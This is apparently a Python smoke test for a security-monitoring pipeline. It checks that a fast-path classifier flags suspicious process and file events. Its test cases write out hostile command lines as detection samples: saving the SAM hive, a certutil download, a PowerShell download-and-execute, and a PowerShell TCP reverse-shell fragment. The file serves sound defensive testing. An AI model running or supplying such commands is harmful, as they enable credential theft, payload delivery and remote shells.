"""Smoke test for pre-registered fast-path patterns. Disposable."""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from pipeline.events import SecurityEvent, EventType
from pipeline.fast_path import classify_fast

cases = [
    (EventType.PROCESS_SPAWN, {"cmdline": "reg save HKLM\\SAM C:\\sam.bak", "name": "reg.exe"}, True),
    (EventType.PROCESS_SPAWN, {"cmdline": "certutil.exe -urlcache -split -f http://x/y.exe", "name": "certutil.exe"}, True),
    (EventType.PROCESS_SPAWN, {"cmdline": 'powershell -c IEX (New-Object Net.WebClient).DownloadString("x")', "name": "powershell.exe"}, True),
    (EventType.PROCESS_SPAWN, {"cmdline": 'powershell -c New-Object System.Net.Sockets.TCPClient("x",4444)', "name": "powershell.exe"}, True),
    (EventType.FILE_CREATE, {"path": "C:\\Windows\\System32\\malware.exe"}, True),
    (EventType.FILE_CREATE, {"path": "C:\\Users\\me\\authorized_keys"}, True),
    (EventType.FILE_CREATE, {"path": "C:\\Users\\me\\.ssh\\authorized_keys"}, True),
    (EventType.PROCESS_SPAWN, {"cmdline": "cmd /c echo hello", "name": "cmd.exe"}, False),
    (EventType.FILE_CREATE, {"path": "C:\\Windows\\System32\\LogFiles\\app.log"}, False),
    (EventType.FILE_CREATE, {"path": "C:\\Users\\me\\app.js"}, False),
]
ok_count = 0
for evt_type, detail, expected in cases:
    ev = SecurityEvent(event_type=evt_type, detail=detail)
    matched = classify_fast(ev) is not None
    ok = matched == expected
    ok_count += int(ok)
    print(("OK  " if ok else "FAIL"), evt_type.value, "->", "matched" if matched else "no", "(expected", "matched)" if expected else "no)")
print(f"\n{ok_count}/{len(cases)} pass")
